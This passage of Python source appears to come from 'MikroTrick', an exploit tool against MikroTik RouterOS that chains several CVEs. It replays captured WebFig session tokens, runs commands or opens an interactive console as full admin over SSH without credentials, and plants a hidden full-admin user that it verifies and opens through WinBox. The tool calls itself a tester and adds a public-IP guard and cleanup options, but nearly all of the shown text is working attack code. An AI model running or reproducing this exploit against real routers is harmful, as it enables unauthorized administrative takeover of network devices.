        say("[*] capture connection closed WITHOUT logout -> token still valid")

    session, auth = webfig_replay_session(args.host, args.webfig_port, token, args.timeout)
    try:
        user = auth.get("sff000a", "?")
        policy = auth.get("uff000b", "?")
        board = auth.get("s15", "?")
        if isinstance(policy, int):
            policy_s = f"0x{policy:x} ({policy})"
        else:
            policy_s = str(policy)
        say(f"[+] TOKEN REPLAY OK on fresh ECDH session: user={user} policy={policy_s} board={board}")
        if captured:
            say("[+] CVE-2026-89035 reproduced: captured token authenticated without username/password")

        try:
            st, rep = session.post_msg({"Uff0001": [24, 1], "uff0007": 0xfe000d})
            if st == 200 and isinstance(rep, list) and rep:
                ident = rep[0].get("sc", "?")
                ver = rep[0].get("sd", "?")
                say(f"[+] authenticated read /system identity: identity={ident} version={ver}")
        except Exception as exc:  # noqa: BLE001
            say(f"[!] identity read via token failed: {exc}")

        try:
            users = _wf_list_users(session)
            names = ", ".join(str(u.get("s1", "?")) for u in users) or "(none)"
            say(f"[+] authenticated read /user: {len(users)} user(s): {names}")
        except Exception as exc:  # noqa: BLE001
            say(f"[!] user list via token failed: {exc}")

        plant = bool(getattr(args, "plant", False))
        cleanup = bool(getattr(args, "cleanup", False))
        new_user = getattr(args, "new_user", None) or "webfigbypass"
        new_password = getattr(args, "new_password", None) or "webfigbypass"

        if cleanup and not plant:
            name = _safe(new_user, "--new-user")
            removed = _wf_remove_user(session, name)
            if removed:
                say(f"[+] temporary user {name} removed via replayed token")
            else:
                say(f"[*] temporary user {name} not present")
            return 0

        if plant:
            name = _safe(new_user, "--new-user")
            password = _safe(new_password, "--new-password")
            try:
                if _wf_remove_user(session, name):
                    say(f"[*] removed pre-existing temp user {name}")
            except Exception as exc:  # noqa: BLE001
                say(f"[!] pre-remove {name} failed: {exc}")
            st, reply = session.post_msg({
                "Uff0001": [13, 1], "uff0007": 0xfe0005,
                "s1": name, "u2": 3, "s1d": password, "s1e": password,
                "sfe0009": "mikrotrick webfig replay",
            })
            if st != 200:
                say(f"[!] add user failed: HTTP {st}")
                return 1
            err = _wf_reply_error(reply)
            if err:
                say(f"[!] add user failed: {err}")
                return 1
            say(f"[+] temporary full-admin user created via replayed token: {name} / {password}")

            if getattr(args, "winbox", True):
                say(f"[*] testing WinBox login with {name} on {args.host}:{args.winbox_port} ...")
                try:
                    _winbox_login(args.host, args.winbox_port, name, password)
                    say("[+] WinBox login OK with the WebFig-planted user")
                except Exception as exc:  # noqa: BLE001
                    say(f"[!] WinBox login failed: {type(exc).__name__}: {exc}")
                    if not cleanup:
                        say(f"[*] remove later with: --host {args.host} --webfig-port {args.webfig_port} webfig-replay --token {token} --cleanup --new-user {name}")
                    return 1

            if getattr(args, "open", False):
                binary = find_winbox_bin(getattr(args, "winbox_bin", None))
                if not binary:
                    say("[!] WinBox GUI binary not found. Pass --winbox-bin /path/to/WinBox")
                    return 1
                connect_to = args.host if args.winbox_port == 8291 else f"{args.host}:{args.winbox_port}"
                cmdline = [binary, connect_to, name, password]
                say(f"[*] launching native WinBox: {' '.join(shlex.quote(x) for x in cmdline)}")
                proc = subprocess.Popen(cmdline, start_new_session=True)
                say(f"[+] WinBox launched (pid {proc.pid})")
                if getattr(args, "cleanup_after", False):
                    proc.wait()
                    _wf_remove_user(session, name)
                    say(f"[+] {name} removed after WinBox closed")
            elif cleanup:
                _wf_remove_user(session, name)
                left = [u for u in _wf_list_users(session) if u.get("s1") == name]
                if left:
                    say(f"[!] failed to remove {name}")
                    return 1
                say(f"[+] temporary user {name} removed via replayed token")
            else:
                say(f"[*] remove temp user later with: --host {args.host} --webfig-port {args.webfig_port} webfig-replay --token {token} --cleanup --new-user {name}")
        return 0
    finally:
        session.close()

def cmd_report(args) -> int:
    say("=" * 64)
    say(" MikroTrick / WebFig pre-auth audit report")
    say(f" Target: {args.host}  SSH:{args.ssh_port}  WebFig:{args.webfig_port}")
    say("=" * 64)
    vulnerable = detect(args.host, args.ssh_port)
    say()
    webfig_probe(args.host, args.webfig_port)
    say()
    if vulnerable:
        try:
            t, chan = open_admin_channel(args.host, args.ssh_port, args.timeout, verbose=False)
            try:
                out = console_run(chan, "/system identity print", args.timeout)
                say("[+] no-credential full-admin exec OK:")
                say(out if out else "(no output)")
            finally:
                t.close()
        except Exception as exc:  # noqa: BLE001
            say(f"[!] exploit chain failed: {type(exc).__name__}: {exc}")
            return 1
    else:
        say("[-] SSH chain not confirmed (patched on 7.24.8/7.25); skipping no-credential exec")
        say(f"[*] Hidden path on 7.24.8/7.25: webfig-replay --password <pw>  (CVE-2026-89035 token replay)")
    return 0 if vulnerable else 1


# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------

def build_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(
        description="MikroTrick RouterOS tester (CVE-2026-67279 + CVE-2026-86060 + CVE-2026-89035 token replay)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__.split("Examples", 1)[1] if "Examples" in __doc__ else None,
    )
    p.add_argument("--host", default=DEFAULT_HOST, help=f"router IP (default {DEFAULT_HOST})")
    p.add_argument("--ssh-port", type=int, default=22, help="SSH port (default 22)")
    p.add_argument("--webfig-port", type=int, default=80, help="WebFig HTTP port (default 80)")
    p.add_argument("--timeout", type=float, default=12.0, help="per-step timeout seconds (default 12)")
    p.add_argument("--allow-public", action="store_true", help="allow a public IP target")

    sub = p.add_subparsers(dest="cmd", required=True)

    sub.add_parser("detect", help="safe CVE-2026-67279 differential detection")

    ex = sub.add_parser("exec", help="run one RouterOS command as full admin (no creds)")
    ex.add_argument("command", nargs="?", default="/system identity print",
                    help='RouterOS command, e.g. "/system identity print" '
                         '(default: "/system identity print")')

    sub.add_parser("shell", help="interactive full-admin console (no creds)")

    pl = sub.add_parser("plant", help="create temporary full user and test WinBox login")
    pl.add_argument("--user", default="bypass", help="temporary username (default bypass)")
    pl.add_argument("--password", default="bypass", help="temporary password (default bypass)")
    pl.add_argument("--winbox", dest="winbox", action="store_true", default=True,
                    help="verify login through WinBox protocol (default on)")
    pl.add_argument("--no-winbox", dest="winbox", action="store_false",
                    help="skip the WinBox login verification")
    pl.add_argument("--winbox-port", type=int, default=8291, help="WinBox port (default 8291)")
    pl.add_argument("--cleanup", action="store_true",
                    help="remove the temporary user after the WinBox login test")

    cl = sub.add_parser("cleanup", help="remove the temporary user via the chain")
    cl.add_argument("--user", default="bypass", help="username to remove (default bypass)")

    op = sub.add_parser("open", help="plant user then launch native WinBox GUI already logged in")
    op.add_argument("--user", default="bypass", help="temporary username (default bypass)")
    op.add_argument("--password", default="bypass", help="temporary password (default bypass)")
    op.add_argument("--winbox-port", type=int, default=8291, help="WinBox port (default 8291)")
    op.add_argument("--winbox-bin", default=None, help="path to native WinBox executable")
    op.add_argument("--cleanup-after", action="store_true",
                    help="wait for WinBox to exit, then remove the temporary user")

    sub.add_parser("webfig", help="safe probe of the WebFig /jsproxy attack surface")

    wr = sub.add_parser(
        "webfig-replay",
        help="CVE-2026-89035 WebFig token replay across a fresh ECDH session",
    )
    wr.add_argument("--token", default=None,
                    help="captured WebFig session token (s2d); if omitted, --password captures one")
    wr.add_argument("--username", default="admin",
                    help="username used only to capture a token (default admin)")
    wr.add_argument("--password", default=None,
                    help="password used only to capture a token; use --password '' for blank")
    wr.add_argument("--plant", action="store_true",
                    help="add a temporary full-admin user through the replayed session")
    wr.add_argument("--new-user", default="webfigbypass",
                    help="temporary username for --plant/--cleanup (default webfigbypass)")
    wr.add_argument("--new-password", default="webfigbypass",
                    help="temporary password for --plant (default webfigbypass)")
    wr.add_argument("--winbox", dest="winbox", action="store_true", default=True,
                    help="verify the planted user through WinBox protocol (default on)")
    wr.add_argument("--no-winbox", dest="winbox", action="store_false",
                    help="skip the WinBox login verification")
    wr.add_argument("--winbox-port", type=int, default=8291, help="WinBox port (default 8291)")
    wr.add_argument("--cleanup", action="store_true",
                    help="remove the temporary user via the replayed token (after --plant, or alone)")
    wr.add_argument("--open", action="store_true",
                    help="with --plant, launch native WinBox already logged in")
    wr.add_argument("--winbox-bin", default=None, help="path to native WinBox executable")
    wr.add_argument("--cleanup-after", action="store_true",
                    help="with --open, wait for WinBox to exit then remove the temporary user")

    sub.add_parser("report", help="detect + webfig probe + no-credential exec")

    return p


def main(argv=None) -> int:
    p = build_parser()
    args = p.parse_args(argv)
    if not args.allow_public:
        check_hostname(args.host)

    handlers = {
        "detect": lambda a: 0 if detect(a.host, a.ssh_port) else 1,
        "exec": cmd_exec,
        "shell": cmd_shell,
        "plant": cmd_plant,
        "open": cmd_open,
        "cleanup": cmd_cleanup,
        "webfig": cmd_webfig,
        "webfig-replay": cmd_webfig_replay,
        "report": cmd_report,
    }
    try:
        return handlers[args.cmd](args)
    except KeyboardInterrupt:
        say("\n[!] interrupted")
        return 130
    except (OSError, RuntimeError, paramiko.SSHException) as exc:
        say(f"[!] {type(exc).__name__}: {exc}")
        return 1


if __name__ == "__main__":
    raise SystemExit(main())
